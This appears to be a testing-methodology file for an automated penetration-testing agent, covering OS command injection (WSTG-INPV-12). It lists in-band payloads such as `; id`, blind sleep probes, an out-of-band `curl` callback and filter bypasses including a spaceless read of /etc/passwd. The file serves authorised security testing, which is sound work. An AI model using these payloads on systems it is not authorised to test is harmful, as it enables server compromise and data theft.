---
name: command-injection
category: input-validation
description: WSTG-INPV-12 — find parameters whose value reaches an OS shell and inject shell metacharacters. Prove it in-band (command output in the response) or blind (time delay / out-of-band callback). High-impact, so escalate only with benign, reversible proof.
cwe_ids: [CWE-78, CWE-77]
owasp_id: WSTG-INPV-12
applies_to:
  tech: []
  methods: []
  endpoint: [has_params, has_body]
  auth: any
  scope: endpoint
---

# OS Command Injection (WSTG-INPV-12)

A parameter whose value is passed to a shell: diagnostics (`ping`, `nslookup`, `host`, `traceroute`),
file/media tools (`convert`, `ffmpeg`, `pdf`, `zip`), git/build hooks, a filename handed to a CLI. If the
input isn't strictly argument-escaped, shell metacharacters run extra commands. Proof is either the
command's output in the response (in-band) or a measurable side effect (blind).

# When this applies

Params that feed a system utility: host/ip/domain fields, filename/path handed to a converter, archive
names, any "run"/"export"/"process" feature that shells out.

# 1. In-band command injection

- Append a separator + a benign command and look for its output in the response (`http_replay`):
  - `; id`  `| id`  `& whoami`  `` `id` ``  `$(id)`  `%0a id` (newline).
  - On a `ping` field: `127.0.0.1; id`, `127.0.0.1 | whoami`.
- Evidence = `uid=…`/a hostname/dir listing appearing in the response that the normal feature would never
  produce. Baseline vs probe.

# 2. Blind command injection (no output)

- **Time-based:** inject a sleep and measure: `; sleep 10` (*nix), `& ping -n 10 127.0.0.1` (Windows),
  `$(sleep 10)`. A response that stalls ~10s on the sleep payload but not on `sleep 0` = execution. Repeat
  to rule out jitter.
- **Out-of-band:** `oob_generate` a callback host, inject `; curl http://<oob>/<token>` / `nslookup <oob>`,
  and `oob_check` for the hit — proves execution with zero response change.

# 3. Bypasses to try before clean

Metacharacter filters are leaky: alternate separators (`%0a`, `|`, `&&`, `;`, `` ` ``, `$()`), spaceless
(`{cat,/etc/passwd}`, `$IFS`), quoting/concatenation (`w'h'oami`), and encoding. Try these before
concluding a param is safe.

# How to test (tools)

- `http_replay` / `http_replay_raw` — inject separators+benign command, baseline vs probe, measure timing
  for blind, apply the bypass set. Read the body; a generic error is not execution.
- `oob_generate` / `oob_check` — the reliable proof for blind injection (callback from the server).

# How to report

- Report **confirmed** command injection with the payload and the evidence: command output in-band, a
  reproducible ~Ns time delay, or an OOB callback. This is typically critical (RCE on the server).
- Keep proof **benign and reversible** (`id`/`whoami`/`sleep`) — never a destructive command on a live
  engagement.
- A param that is strictly argument-escaped (every separator + bypass held) is **clean** — record covered
  with what was tried.
